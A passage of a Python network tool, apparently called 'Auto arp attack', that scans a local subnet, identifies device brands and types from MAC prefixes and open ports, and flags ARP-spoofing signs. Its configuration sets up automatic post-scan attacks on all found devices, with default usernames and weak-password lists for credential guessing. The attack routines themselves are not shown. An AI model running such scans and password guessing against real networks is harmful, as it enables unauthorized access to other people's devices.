#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
Auto arp attack — 内网 IP-MAC 扫描、设备识别、自动攻击验证与 Wireshark 辅助（Windows 优先）

输出表格直接给出：品牌（中文）、设备类型（手机/电脑/网络设备/打印机/摄像头…）、
厂商原始名称（IEEE OUI）、MAC、在线轮次、风险标记。

扫描边界
 1. 本机能连接网络，不代表脚本能扫描该网络，也不代表已获得扫描许可。
 2. auto 模式默认只根据本机物理网卡的 IPv4 地址和掩码推算本地广播域网段，
    不会发现互联网上的任意网络。
 3. 手动 -s 指定网段时，默认要求网段完整落在本机二层广播域内；跨三层网段
    需要显式加 --allow-offlink，且实际响应仍取决于路由、防火墙和网络策略。
 4. ARP 只适用于本机二层网络；跨路由目标通常只能看到网关或代理的应答。
 5. 交互终端会在扫描前要求输入 yes 确认已获授权；自动化执行使用 --yes。

关键特性
 1. 扫描引擎：Windows 原生 SendARP（iphlpapi），免 nmap、免管理员、免 Npcap。
    /17（32766 台）单轮约 100 秒；/24 约 4 秒。
 2. 品牌识别：优先读 IEEE 全量 OUI 库（oui.csv，40620 条），其次 nmap-mac-prefixes /
    Wireshark manuf，最后内置精简表。找不到时明确标注"未知（前缀 XXXXXX 未收录）"。
 3. 设备类型：品牌映射 + 端口指纹细化（62078=iPhone、5555=安卓、445/3389=Windows、
    9100/515=打印机、554=摄像头、22=类 Unix）。
 4. 多轮采集做 ARP 欺骗初筛：MAC 变更、同 MAC 多 IP、间歇在线。
 5. Excel 四张表：扫描汇总 / 品牌统计 / MAC明细 / 异常清单（+扫描参数）。

用法（交互终端扫描前输入 yes 确认；--yes 跳过交互确认）
  python saomiao.py                                    # 默认 CONFIG，3 轮
  python saomiao.py --yes -s 10.130.128.0/17 -r 1 -w 1024   # 单轮快速盘点
  python saomiao.py --yes --attack all                 # 扫描后直接攻击全部候选
  python saomiao.py --yes -s 10.0.1.0/24 --allow-offlink     # 显式允许跨三层尝试
  python saomiao.py --update-oui                       # 联网更新 IEEE OUI 库到脚本目录
  python saomiao.py --yes -o D:\ipmac.xlsx -x 10.130.129.133
"""

from __future__ import annotations

import argparse
import base64
import csv
import ctypes
import ftplib
import http.client
import io
import ipaddress
import os
import re
import shutil
import signal
import socket
import ssl
import struct
import subprocess
import sys
import tempfile
import threading
import time
import urllib.request
from collections import defaultdict
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime

from openpyxl import Workbook
from openpyxl.styles import Alignment, Border, Font, PatternFill, Side
from openpyxl.utils import get_column_letter

# ============================ 默认配置 ============================
CONFIG = {
    # ── 扫描范围：auto = 自动识别，换任何网络都免配置 ─────────────────────
    #   运行时会解析 ipconfig /all，把本机每张物理网卡的「IP + 掩码」算成广播域网段，
    #   全部纳入扫描，并跳过 VMware/VirtualBox/Hyper-V/Radmin/Tailscale/VPN 等虚拟网卡。
    #   宿舍 /24、公司 /23、校园网 /16 都会自动适配；也能同时扫有线+无线两块网卡。
    #   要用固定网段时把它写成 "10.130.0.0/16" 这种 CIDR，或命令行 -s 临时覆盖。
    "subnet": "auto",
    "rounds": 3,                   # 3 轮足够看出 MAC 漂移（ARP 欺骗/地址冲突）
    "workers": 1024,               # 大网单轮约 200s；怕影响网络就降到 512
    "interval": 60,                # 轮次间隔 60 秒；小网（≤1024 台）自动缩短为 5 秒
    "engine": "auto",              # auto / sendarp / nmap / arp
    "output": r"C:\Users\35854\Desktop\内网_IPMAC_结果.xlsx",   # 固定存桌面
    # 想让结果跟着脚本走（拷到哪存哪），改成：
    # "output": os.path.join(os.path.dirname(os.path.abspath(__file__)), "内网_IPMAC_结果.xlsx"),
    "exclude": "",                 # 额外排除，如 "192.168.1.1,192.168.1.0/28"
    "exclude_self": True,          # 自动排除本机所有 IP
    "include_virtual": False,      # True = 连虚拟网卡（VMware/VPN）的网段一起扫
    "max_hosts": 262144,           # 地址上限（/14），防止误填大网段直接跑爆
    "retries": 1,                  # 每轮 ARP 补测遍数；无线环境丢包多可设 2~3
    "nmap_args": "-sn -PR -T4 --max-retries 1",
    "oui_file": "",                # 指定 OUI 库文件，留空自动探测
    "allow_offlink": False,        # 手动 -s 网段未完整落在本机二层广播域时，是否允许继续
    "confirm_scan": True,          # 扫描前确认目标范围/授权；非交互终端需要 --yes
    "fingerprint": True,           # 对在线主机做端口指纹，细化手机/电脑
    "fp_timeout": 0.6,
    "fp_host_workers": 8,          # 端口指纹：同时处理的主机数（限制 TCP 并发）
    "fp_port_workers": 4,          # 端口指纹：每台主机同时探测的端口数
    # ── 扫描完成后的自动攻击 ───────────────────────────────────────────
    "attack_targets": None,        # None=扫描后交互选择编号；"all"=全部；"1,3-5"=指定编号；"0"=跳过
    "attack_users": ["root", "admin", "administrator", "user", "sa", "postgres"],
    "attack_passwords": ["", "admin", "123456", "password", "root", "toor",
                         "admin123", "12345678", "123456789", "1234", "111111", "P@ssw0rd"],
    # ── Wireshark / tshark 抓包辅助 ─────────────────────────────────────
    "wireshark": True,             # 攻击期间用 tshark 抓包，攻击结束后提取报文证据
    "admin_prompt": True,          # 非管理员启动且启用抓包时弹窗询问是否以管理员身份重启
    "wireshark_gui": None,         # None=交互终端自动用 Wireshark 打开抓包；True/False 强制开关
    "wireshark_interface": "",     # 留空自动按目标网段匹配；也可填 tshark -D 的编号/设备名/接口名
    "wireshark_max_mb": 512,       # 单个抓包文件大小上限，0=不限制
}
# ==================================================================

TOOL_NAME = "Auto arp attack"
IS_WINDOWS = os.name == "nt"
UNKNOWN = "无MAC"
NO_VENDOR = "未知（未收录）"
OUI_URL = "https://standards-oui.ieee.org/oui/oui.csv"

# 广播/组播/保留 MAC 前缀
_BAD_MAC_PREFIX = ("FF:FF:FF:FF:FF:FF", "00:00:00:00:00:00", "01:00:5E", "33:33", "01:80:C2")


# ------------------------------------------------------------------
# 基础工具
# ------------------------------------------------------------------
def normalize_mac(raw) -> str | None:
    """aa-bb-cc-dd-ee-ff / AA:BB:.. / aabb.ccdd.eeff / aabbccddeeff -> AA:BB:CC:DD:EE:FF"""
    if not raw:
        return None
    s = str(raw).strip().upper().replace("-", ":").replace(".", "")
    if not s:
        return None
    if ":" not in s and len(s) == 12:
        s = ":".join(s[i:i + 2] for i in range(0, 12, 2))
    parts = s.split(":")
    if len(parts) != 6:
        return None
    out = []
    for p in parts:
        if not p or len(p) > 2:
            return None
        try:
            out.append("%02X" % int(p, 16))
        except ValueError:
            return None
    mac = ":".join(out)
    return None if mac.startswith(_BAD_MAC_PREFIX) else mac


def mac_is_random(mac: str) -> bool:
    """U/L 位为 1 表示本地管理地址（手机随机化 MAC / 虚拟网卡常见）"""
    try:
        return bool(int(mac.split(":")[0], 16) & 0x02)
    except Exception:
        return False


def ip_key(ip: str):
    try:
        return int(ipaddress.IPv4Address(ip))
    except ValueError:
        return 1 << 32


def local_ipv4_set() -> set[str]:
    ips: set[str] = set()
    try:
        for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
            ips.add(info[4][0])
    except Exception:
        pass
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 53))
        ips.add(s.getsockname()[0])
        s.close()
    except Exception:
        pass
    return {ip for ip in ips if not ip.startswith("127.")}


# ------------------------------------------------------------------
# 品牌识别：厂商名 -> 中文品牌 + 设备类型
# 规则按顺序匹配，先命中先用
# ------------------------------------------------------------------
BRAND_RULES: list[tuple[str, str, str]] = [
    # —— 手机为主 ——
    (r"^APPLE", "苹果", "手机/电脑"),
    (r"APPLE,? ?INC", "苹果", "手机/电脑"),
    (r"SAMSUNG", "三星", "手机/家电"),
    (r"XIAOMI", "小米", "手机/IoT"),
    (r"GUANGDONG OPPO|^OPPO", "OPPO", "手机"),
    (r"^VIVO|VIVO MOBILE", "vivo", "手机"),
    (r"HONOR DEVICE|^HONOR", "荣耀", "手机"),
    (r"ONEPLUS", "一加", "手机"),
    (r"MEIZU", "魅族", "手机"),
    (r"REALME", "realme", "手机"),
    (r"MOTOROLA", "摩托罗拉", "手机"),
    (r"NUBIA", "努比亚", "手机"),
    (r"TCL", "TCL", "手机/家电"),
    (r"HTC", "HTC", "手机"),
    (r"BLACKBERRY|RIM ", "黑莓", "手机"),
    (r"LENOVO", "联想", "电脑/手机"),
    (r"ZTE", "中兴", "手机/网络设备"),
    (r"NOKIA", "诺基亚", "手机/网络设备"),
    (r"SONY MOBILE|SONY ERICSSON", "索尼", "手机"),
    # —— 电脑为主 ——
    (r"ASUSTEK|ASUS ", "华硕", "电脑"),
    (r"MICRO-STAR|MSI ", "微星", "电脑"),
    (r"GIGA-BYTE|GIGABYTE", "技嘉", "电脑"),
    (r"DELL", "戴尔", "电脑"),
    (r"HEWLETT[- ]PACKARD|^HP INC|^HP$", "惠普", "电脑/打印机"),
    (r"ACER|^ACER", "宏碁", "电脑"),
    (r"TOSHIBA", "东芝", "电脑"),
    (r"FUJITSU", "富士通", "电脑"),
    (r"SONY ", "索尼", "电脑/相机"),
    (r"^LENOVO", "联想", "电脑/手机"),
    (r"RAZER", "雷蛇", "电脑"),
    (r"CLEVO|TONG FANG|HASEE", "蓝天/神舟", "电脑"),
    (r"INTEL", "英特尔", "电脑（板载网卡）"),
    (r"REALTEK", "瑞昱", "电脑（板载网卡）"),
    (r"MICROSOFT", "微软", "电脑/游戏机"),
    (r"GOOGLE", "谷歌", "手机/IoT"),
    # —— 网络设备 ——
    (r"HUAWEI", "华为", "网络设备/手机"),
    (r"H3C|NEW H3C", "新华三", "网络设备"),
    (r"RUIJIE", "锐捷", "网络设备"),
    (r"TP-?LINK|TP-LINK", "TP-LINK", "网络设备"),
    (r"TENDA", "腾达", "网络设备"),
    (r"CISCO", "思科", "网络设备"),
    (r"JUNIPER", "瞻博", "网络设备"),
    (r"ARUBA", "Aruba", "网络设备"),
    (r"UBIQUITI", "Ubiquiti", "网络设备"),
    (r"MIKROTIK", "MikroTik", "网络设备"),
    (r"D-LINK", "友讯", "网络设备"),
    (r"NETGEAR", "网件", "网络设备"),
    (r"ZYXEL", "合勤", "网络设备"),
    (r"RUCKUS|BROCADE", "Ruckus", "网络设备"),
    (r"ERICSSON", "爱立信", "网络设备"),
    (r"ALCATEL", "阿尔卡特朗讯", "网络设备"),
    # —— 打印机 ——
    (r"CANON", "佳能", "打印机/相机"),
    (r"SEIKO EPSON|EPSON", "爱普生", "打印机"),
    (r"BROTHER", "兄弟", "打印机"),
    (r"XEROX", "施乐", "打印机"),
    (r"RICOH", "理光", "打印机"),
    (r"KYOCERA", "京瓷", "打印机"),
    (r"LEXMARK", "利盟", "打印机"),
    (r"KONICA MINOLTA", "柯尼卡美能达", "打印机"),
    # —— 摄像头 / 安防 ——
    (r"HIKVISION", "海康威视", "摄像头/安防"),
    (r"DAHUA", "大华", "摄像头/安防"),
    (r"UNIVIEW", "宇视", "摄像头/安防"),
    (r"AXIS COMMUNICATION", "安讯士", "摄像头"),
    # —— IoT / 开发板 ——
    (r"ESPRESSIF", "乐鑫", "IoT/智能硬件"),
    (r"RASPBERRY PI", "树莓派", "IoT/开发板"),
    (r"ARDUINO", "Arduino", "IoT/开发板"),
    (r"AMAZON", "亚马逊", "IoT/智能音箱"),
    (r"SONOS", "Sonos", "IoT/音箱"),
    (r"LG INNOTEK|LG ELECTRONICS", "LG", "家电/手机"),
    (r"PHILIPS", "飞利浦", "家电/IoT"),
    (r"PANASONIC", "松下", "家电/电脑"),
    (r"HAIER", "海尔", "家电"),
    (r"MIDEA", "美的", "家电"),
    (r"GREE", "格力", "家电"),
    # —— 虚拟化 ——
    (r"VMWARE", "VMware", "虚拟机"),
    (r"VIRTUALBOX|ORACLE", "VirtualBox", "虚拟机"),
    (r"QEMU|XEN ", "QEMU/Xen", "虚拟机"),
    (r"PARALLELS", "Parallels", "虚拟机"),
    # —— 代工厂（品牌未直接暴露） ——
    (r"HON HAI|FOXCONN", "富士康（代工）", "电脑/手机"),
    (r"COMPAL", "仁宝（代工）", "电脑"),
    (r"PEGATRON", "和硕（代工）", "电脑/手机"),
    (r"WISTRON", "纬创（代工）", "电脑"),
    (r"QUANTA", "广达（代工）", "电脑"),
    (r"INVENTEC", "英业达（代工）", "电脑"),
    (r"MURATA", "村田（模组）", "WiFi 模组"),
    (r"AZUREWAVE", "海华（WiFi 模组）", "WiFi 模组"),
    (r"LITE-?ON", "建兴（光驱/网卡）", "电脑配件"),
]

# 内置精简表：只在找不到任何 OUI 库文件时兜底（覆盖最常见品牌）
BUILTIN_OUI: dict[str, str] = {
    "000393": "Apple, Inc.", "001EC2": "Apple, Inc.",
    "002312": "Apple, Inc.", "002500": "Apple, Inc.", "0026BB": "Apple, Inc.",
    "3C0754": "Apple, Inc.", "406C8F": "Apple, Inc.", "6C709F": "Apple, Inc.",
    "705681": "Apple, Inc.", "7831C1": "Apple, Inc.", "8C2937": "Apple, Inc.",
    "A45E60": "Apple, Inc.", "AC293A": "Apple, Inc.", "D89E3F": "Apple, Inc.",
    "F01898": "Apple, Inc.", "F4F15A": "Apple, Inc.",
    "0000F0": "Samsung Electronics", "0012FB": "Samsung Electronics", "0015B9": "Samsung Electronics",
    "002454": "Samsung Electronics", "3C5A37": "Samsung Electronics", "5C0A5B": "Samsung Electronics",
    "8425DB": "Samsung Electronics", "D0176A": "Samsung Electronics", "E8508B": "Samsung Electronics",
    "00259E": "Huawei Technologies", "00E0FC": "Huawei Technologies", "286ED4": "Huawei Technologies",
    "28DEE5": "Huawei Technologies", "4846FB": "Huawei Technologies", "5C7D5E": "Huawei Technologies",
    "70723C": "Huawei Technologies", "78D752": "Huawei Technologies", "8828B3": "Huawei Technologies",
    "8C34FD": "Huawei Technologies", "C894BB": "Huawei Technologies", "F4559C": "Huawei Technologies",
    "0C1DAF": "Xiaomi Communications", "286C07": "Xiaomi Communications", "34CE00": "Xiaomi Communications",
    "50EC50": "Xiaomi Communications", "64B473": "Xiaomi Communications", "8CBEBE": "Xiaomi Communications",
    "F8A45F": "Xiaomi Communications",
    "3C5AB4": "Guangdong OPPO Mobile", "5C1D8C": "Guangdong OPPO Mobile", "A0F4C1": "Guangdong OPPO Mobile",
    "D8D6DF": "Guangdong OPPO Mobile",
    "2C8D64": "vivo Mobile", "4C1FCC": "vivo Mobile", "8C25FB": "vivo Mobile",
    "A036BC": "ASUSTek COMPUTER INC.", "1C872C": "ASUSTek COMPUTER INC.", "2C56DC": "ASUSTek COMPUTER INC.",
    "D8BBC1": "Micro-Star INTL CO., LTD.", "4CCC6A": "Micro-Star INTL CO., LTD.",
    "0016D3": "Wistron", "F48E38": "Dell Inc.", "18DBF2": "Dell Inc.", "B0A738": "Dell Inc.",
    "3C5282": "Hewlett Packard", "9457A5": "Hewlett Packard", "D48564": "Hewlett Packard",
    "68F728": "Lenovo", "C8BBE9": "Lenovo", "8C1645": "Lenovo",
    "001B21": "Intel Corporate", "3C9509": "Intel Corporate", "A0369F": "Intel Corporate",
    "525400": "QEMU virtual NIC", "080027": "VirtualBox", "005056": "VMware",
    "00155D": "Microsoft Hyper-V", "001C42": "Parallels",
    "B827EB": "Raspberry Pi Foundation", "2CF432": "Espressif Inc.",
    "3C2AF4": "TP-LINK TECHNOLOGIES", "90F652": "TP-LINK TECHNOLOGIES", "A42BB0": "TP-LINK TECHNOLOGIES",
    "000FE2": "H3C Technologies", "3CE5A6": "Hangzhou H3C Technologies",
    "000E1E": "Cisco Systems", "00170F": "Cisco Systems", "F8B7E2": "Cisco Systems",
    "0011D8": "ASUSTek COMPUTER INC.",
}

# 本地管理地址（U/L=1）里约定俗成的虚拟网卡前缀，IEEE 库不收录
LOCAL_OUI: dict[str, str] = {
    "525400": "QEMU/KVM 虚拟网卡",
    "024200": "Docker 网桥",
    "0A0027": "VirtualBox NAT 网卡",
    "02000C": "VirtualBox 虚拟网卡",
    "080027": "VirtualBox",
    "005056": "VMware",
    "000C29": "VMware（自动生成）",
    "00155D": "Microsoft Hyper-V",
    "001C42": "Parallels",
    "000FFE": "Xen 虚拟网卡",
}


def classify_vendor(vendor_raw: str | None) -> tuple[str, str]:
    """厂商名 -> (中文品牌, 默认设备类型)"""
    if not vendor_raw:
        return "未知", "未知"
    up = vendor_raw.upper()
    for pattern, brand, dtype in BRAND_RULES:
        if re.search(pattern, up):
            return brand, dtype
    # 未命中规则时，用厂商名前两段做展示
    short = re.split(r"[,.]", vendor_raw)[0].strip()
    short = re.sub(r"\b(CO|LTD|INC|LIMITED|CORP|CORPORATION|TECHNOLOGIES|TECHNOLOGY|ELECTRONICS|"
                   r"COMMUNICATION|NETWORKS?|GROUP|GMBH|S\.?A\.?|B\.?V\.?|LLC)\b\.?", "",
                   short, flags=re.I).strip(" ,.-")
    return (short or vendor_raw)[:28], "未知"


# ------------------------------------------------------------------
# OUI 库
# ------------------------------------------------------------------
class OuiDB:
    """多来源 OUI 库：oui.csv(4 万条) > manuf / nmap-mac-prefixes > 内置精简表"""

    def __init__(self):
        self.map: dict[str, str] = {}      # 前缀(6 或 7 hex) -> 厂商名
        self.source = "内置精简表"
        self.count = 0

    # ---- 加载 ----
    def load(self, explicit: str = "", script_dir: str = ".") -> "OuiDB":
        candidates = []
        if explicit:
            candidates.append(explicit)
        base = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else script_dir
        for name in ("oui.csv", "oui.txt", "manuf", "manuf.txt", "nmap-mac-prefixes"):
            candidates.append(os.path.join(base, name))
            candidates.append(os.path.join(os.getcwd(), name))
        for extra in (r"C:\Program Files (x86)\Nmap\nmap-mac-prefixes",
                      r"C:\Program Files\Nmap\nmap-mac-prefixes",
                      r"C:\Program Files\Wireshark\manuf",
                      r"C:\Program Files (x86)\Wireshark\manuf",
                      "/usr/share/nmap/nmap-mac-prefixes",
                      "/usr/share/wireshark/manuf",
                      "/usr/share/ieee-data/oui.txt"):
            candidates.append(extra)

        for path in candidates:
            if not path or not os.path.isfile(path):
                continue
            try:
                data = self._parse_file(path)
            except Exception:
                continue
            if data:
                self.map = data
                self.count = len(data)
                self.source = path
                return self

        self.map = dict(BUILTIN_OUI)
        self.count = len(self.map)
        self.source = "内置精简表（建议运行 --update-oui 获取全量库）"
        return self

    @staticmethod
    def _parse_file(path: str) -> dict[str, str]:
        out: dict[str, str] = {}
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            head = f.read(4096)
            f.seek(0)
            is_csv = "," in head.splitlines()[0] if head else False
            if is_csv:
                reader = csv.DictReader(f)
                for row in reader:
                    key = (row.get("Assignment") or "").strip().upper()
                    name = (row.get("Organization Name") or "").strip()
                    if len(key) in (6, 7, 9) and name:
                        out[key] = name
                return out
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                # manuf: "AA:BB:CC<TAB>厂商"  /  nmap: "AABBCC 厂商"
                parts = re.split(r"\t+|\s{2,}", line, maxsplit=1)
                if len(parts) < 2:
                    parts = line.split(" ", 1)
                    if len(parts) < 2:
                        continue
                key = re.sub(r"[^0-9A-Fa-f]", "", parts[0]).upper()
                name = parts[1].strip()
                if len(key) in (6, 7, 9) and name:
                    out[key] = name
        return out

    # ---- 查询 ----
    def lookup(self, mac: str | None) -> tuple[str, str, str]:
        """返回 (厂商原文, 中文品牌, 设备类型)"""
        if not mac or mac == UNKNOWN:
            return NO_VENDOR, "未知", "未知"
        hexs = mac.replace(":", "")
        vendor = ""
        for plen in (9, 7, 6):
            vendor = self.map.get(hexs[:plen], "")
            if vendor:
                break
        if not vendor:
            local = LOCAL_OUI.get(hexs[:6], "")
            if local:
                return local, local.split(" ")[0], "虚拟机"
            brand, dtype = "未知", "未知"
            return f"{NO_VENDOR} {hexs[:6]}", brand, dtype
        brand, dtype = classify_vendor(vendor)
        return vendor, brand, dtype


# ------------------------------------------------------------------
# 引擎 1：Windows SendARP
# ------------------------------------------------------------------
_IPHLPAPI = None


def _iphlpapi():
    global _IPHLPAPI
    if _IPHLPAPI is None:
        _IPHLPAPI = ctypes.windll.iphlpapi
        _IPHLPAPI.SendARP.argtypes = [ctypes.c_ulong, ctypes.c_ulong, ctypes.c_void_p,
                                      ctypes.POINTER(ctypes.c_ulong)]
        _IPHLPAPI.SendARP.restype = ctypes.c_ulong
    return _IPHLPAPI


def send_arp(ip: str) -> str | None:
    try:
        dest = struct.unpack("<I", socket.inet_aton(ip))[0]
    except OSError:
        return None
    buf = ctypes.create_string_buffer(b"\x00" * 8, 8)
    size = ctypes.c_ulong(8)
    try:
        rc = _iphlpapi().SendARP(ctypes.c_ulong(dest), ctypes.c_ulong(0), ctypes.byref(buf), ctypes.byref(size))
    except Exception:
        return None
    if rc == 0 and size.value >= 6:
        return normalize_mac(":".join("%02X" % b for b in buf.raw[:6]))
    return None


def scan_sendarp(hosts: list[str], workers: int, retries: int = 1) -> dict[str, str]:
    """ARP 逐地址探测。无线网段丢包明显，retries>1 时对未响应地址再补测几遍。"""
    result: dict[str, str] = {}
    pending = list(hosts)
    for attempt in range(max(1, retries)):
        if not pending:
            break
        miss: list[str] = []
        with ThreadPoolExecutor(max_workers=max(1, workers)) as ex:
            for ip, mac in zip(pending, ex.map(send_arp, pending, chunksize=32)):
                if mac:
                    result[ip] = mac
                else:
                    miss.append(ip)
        pending = miss
        if attempt + 1 < retries and pending:
            print(f"  第 {attempt + 1} 遍补测：{len(pending)} 个未响应地址重试…")
    return result


# ------------------------------------------------------------------
# 引擎 2：系统 ARP 缓存
# ------------------------------------------------------------------
_ARP_WIN = re.compile(r"^\s*(\d{1,3}(?:\.\d{1,3}){3})\s+([0-9a-fA-F]{2}(?:[-:][0-9a-fA-F]{2}){5})\s+(\S+)")
_ARP_NIX = re.compile(r"\((\d{1,3}(?:\.\d{1,3}){3})\)\s+at\s+([0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5})")


def scan_arp_cache() -> dict[str, str]:
    out: dict[str, str] = {}
    try:
        raw = subprocess.run(["arp", "-a"], capture_output=True, text=True, timeout=30,
                             encoding="utf-8", errors="ignore").stdout
    except Exception:
        return out
    for line in raw.splitlines():
        m = _ARP_WIN.match(line) or _ARP_NIX.search(line)
        if not m:
            continue
        mac = normalize_mac(m.group(2))
        if mac:
            out[m.group(1)] = mac
    return out


# ------------------------------------------------------------------
# 引擎 3：nmap（可选）
# ------------------------------------------------------------------
def find_nmap() -> str | None:
    p = shutil.which("nmap")
    if p:
        return p
    for c in (r"C:\Program Files (x86)\Nmap\nmap.exe", r"C:\Program Files\Nmap\nmap.exe",
              "/usr/bin/nmap", "/usr/local/bin/nmap"):
        if os.path.isfile(c):
            return c
    return None


def scan_nmap(subnet: str, args: str) -> dict[str, str]:
    try:
        import nmap  # type: ignore
    except ImportError as exc:
        raise RuntimeError("未安装 python-nmap：python -m pip install python-nmap") from exc

    exe = find_nmap()
    scanner = nmap.PortScanner(nmap_search_path=(os.path.dirname(exe),) if exe else
                              ("/usr/local/bin", "/usr/bin", "C:\\Program Files (x86)\\Nmap"))
    scanner.scan(hosts=subnet, arguments=args)
    out: dict[str, str] = {}
    for ip in scanner.all_hosts():
        try:
            mac = normalize_mac(scanner[ip]["addresses"].get("mac"))
        except Exception:
            mac = None
        out[ip] = mac or UNKNOWN
    for ip, mac in scan_arp_cache().items():
        if out.get(ip) in (None, UNKNOWN):
            out[ip] = mac
    return out


# ------------------------------------------------------------------
# 端口指纹：细化"手机 / 电脑 / 打印 / 摄像头"
# ------------------------------------------------------------------
FP_PORTS = [21, 22, 23, 80, 135, 139, 443, 445, 515, 548, 554, 631, 1433, 1883,
            2375, 3306, 3389, 5432, 5555, 5900, 5985, 62078, 6379, 8000, 8080, 8090,
            8443, 8888, 9100, 11211, 27017, 9200]
# 这些端口在正常设备上几乎一定关闭；若也"开"，说明对方对任意 SYN 都回 SYN-ACK
FAKE_OPEN_PORTS = (1, 9, 12345, 54321)


def _tcp_open(ip: str, port: int, timeout: float) -> bool:
    s = socket.socket()
    s.settimeout(timeout)
    try:
        return s.connect_ex((ip, port)) == 0
    except Exception:
        return False
    finally:
        try:
            s.close()
        except Exception:
            pass


def detect_all_port_answer(ip: str, timeout: float = 0.6) -> bool:
    """检测「全端口应答」：代理/NAC/蜜罐/透明网关会对任意 SYN 回成功，
    这种设备的端口指纹完全不可信，必须单独标注，不能当打印机/摄像头。"""
    hits = sum(1 for p in FAKE_OPEN_PORTS if _tcp_open(ip, p, timeout))
    return hits >= len(FAKE_OPEN_PORTS) - 1


def fingerprint_ports(ip: str, timeout: float = 0.6, port_workers: int = 4) -> set[int]:
    """对单台主机探测 FP_PORTS。

    port_workers 限制单台主机同时发起的 TCP 连接数；外层还会限制主机并发数，
    避免在大网段里瞬间产生过多连接。需要更快时可以同时提高两个并发参数。
    """
    open_ports: set[int] = set()
    probe_ports = list(FP_PORTS)

    def probe(p: int):
        return p if _tcp_open(ip, p, timeout) else None

    workers = min(max(1, int(port_workers)), len(probe_ports) or 1)
    with ThreadPoolExecutor(max_workers=workers) as ex:
        for r in ex.map(probe, probe_ports):
            if r:
                open_ports.add(r)
    return open_ports


def refine_type(brand: str, default_type: str, ports: set[int] | None) -> tuple[str, str]:
    """用端口指纹细化设备类型，返回 (设备类型, 依据)"""
    if not ports:
        return default_type, ""
    p = ports
    if 62078 in p:
        if brand == "苹果":
            return "苹果手机/平板", "62078(iPhone 同步端口)"
        return default_type, "62078(iPhone 同步端口，但品牌不符需核实)"
    if 5555 in p:
        if brand != "苹果":
            return "安卓手机/平板", "5555(ADB)"
        return default_type, "5555(ADB，但品牌为苹果需核实)"
    if p & {445, 139, 135, 3389, 5985}:
        return "Windows 电脑", f"端口 {sorted(p & {445, 139, 135, 3389, 5985})}"
    if 9100 in p or 515 in p or 631 in p:
        return "打印机", f"端口 {sorted(p & {9100, 515, 631})}"
    if 554 in p or 8000 in p:
        return "摄像头/视频设备", f"端口 {sorted(p & {554, 8000})}"
    if 548 in p:
        return "苹果电脑/时间胶囊", "548(AFP)"
    if 22 in p:
        return "电脑/服务器（类 Unix）", "22(SSH)"
    if p & {80, 443, 8080, 8443}:
        return default_type if default_type != "未知" else "Web 设备", f"端口 {sorted(p & {80, 443, 8080, 8443})}"
    return default_type, f"端口 {sorted(p)}"


# ------------------------------------------------------------------
# 本机网络自动识别（换任何网络都零配置）
# ------------------------------------------------------------------
VIRTUAL_HINTS = (
    "vmware", "virtualbox", "hyper-v", "vethernet", "tap-windows", "tap adapter", "tap-",
    "radmin", "tailscale", "zerotier", "wireguard", "openvpn", "loopback", "bluetooth",
    "wi-fi direct", "npcap", "hamachi", "docker", "wsl", "vpn", "anyconnect", "sangfor",
    "easyconnect", "fortinet", "juniper", "虚拟", "pseudo",
)

_RE_DESC = re.compile(r"(?:Description|描述)\s*[.\s]*:\s*(.+)")
_RE_MAC = re.compile(r"(?:Physical Address|物理地址)\s*[.\s]*:\s*([0-9A-Fa-f]{2}(?:[-:][0-9A-Fa-f]{2}){5})")
_RE_IPV4 = re.compile(r"(?:IPv4 Address|IPv4 地址)\s*[.\s]*:\s*(\d{1,3}(?:\.\d{1,3}){3})")
_RE_MASK = re.compile(r"(?:Subnet Mask|子网掩码)\s*[.\s]*:\s*(\d{1,3}(?:\.\d{1,3}){3})")
_RE_GW = re.compile(r"(?:Default Gateway|默认网关)\s*[.\s]*:\s*(\d{1,3}(?:\.\d{1,3}){3})")


class IfInfo:
    """一个本机 IPv4 接口及其广播域网段"""

    __slots__ = ("name", "desc", "ip", "mask", "net", "gateway", "mac", "is_virtual")

    def __init__(self, name, desc, ip, mask, net, gateway, mac, is_virtual):
        self.name, self.desc, self.ip, self.mask = name, desc, ip, mask
        self.net, self.gateway, self.mac, self.is_virtual = net, gateway, mac, is_virtual

    @property
    def label(self) -> str:
        return f"{self.name}({self.net})"

    def __repr__(self):
        return f"<{self.name} {self.ip}/{self.net.prefixlen} gw={self.gateway or '-'}>"


def list_local_interfaces(include_virtual: bool = False) -> list["IfInfo"]:
    """解析 ipconfig /all，返回可用 IPv4 接口；按掩码推出每张网卡的广播域网段"""
    try:
        raw = subprocess.run(["ipconfig", "/all"], capture_output=True, timeout=30,
                             encoding="gbk", errors="ignore").stdout
    except Exception:
        return []

    blocks: list[list[str]] = []
    for line in raw.splitlines():
        if line and not line[0].isspace() and line.rstrip().endswith(":"):
            blocks.append([line.rstrip(":")])
        elif blocks:
            blocks[-1].append(line)

    out: list[IfInfo] = []
    skip_nets = (ipaddress.ip_network("127.0.0.0/8"),
                 ipaddress.ip_network("169.254.0.0/16"),
                 ipaddress.ip_network("0.0.0.0/8"))
    for blk in blocks:
        head = blk[0]
        text = "\n".join(blk[1:])
        desc = (_RE_DESC.search(text).group(1).strip() if _RE_DESC.search(text) else "")
        mac = (_RE_MAC.search(text).group(1).replace("-", ":").upper() if _RE_MAC.search(text) else "")
        mask = _RE_MASK.search(text)
        gw = _RE_GW.search(text)
        ips = _RE_IPV4.findall(text)
        if not ips or not mask:
            continue
        low = (head + " " + desc).lower()
        is_virtual = any(h in low for h in VIRTUAL_HINTS)
        if is_virtual and not include_virtual:
            continue
        for ip in ips:
            try:
                net = ipaddress.ip_network(f"{ip}/{mask.group(1)}", strict=False)
            except ValueError:
                continue
            if net.prefixlen >= 31 or any(net.subnet_of(s) for s in skip_nets):
                continue
            out.append(IfInfo(head.strip(), desc, ip, mask.group(1), net,
                              gw.group(1) if gw else "", mac, is_virtual))
    return out


def _onlink_coverage(target: ipaddress.IPv4Network,
                     nets: list[ipaddress.IPv4Network]) -> tuple[int, int, float]:
    """计算 target 中有多少地址落在本机 on-link 网段内。

    多个本机接口网段可能重叠；先合并区间再计数，避免重复计算覆盖比例。
    返回 (inside, total, ratio)。
    """
    lo, hi = int(target.network_address), int(target.broadcast_address)
    intervals: list[tuple[int, int]] = []
    for net in nets:
        a = max(lo, int(net.network_address))
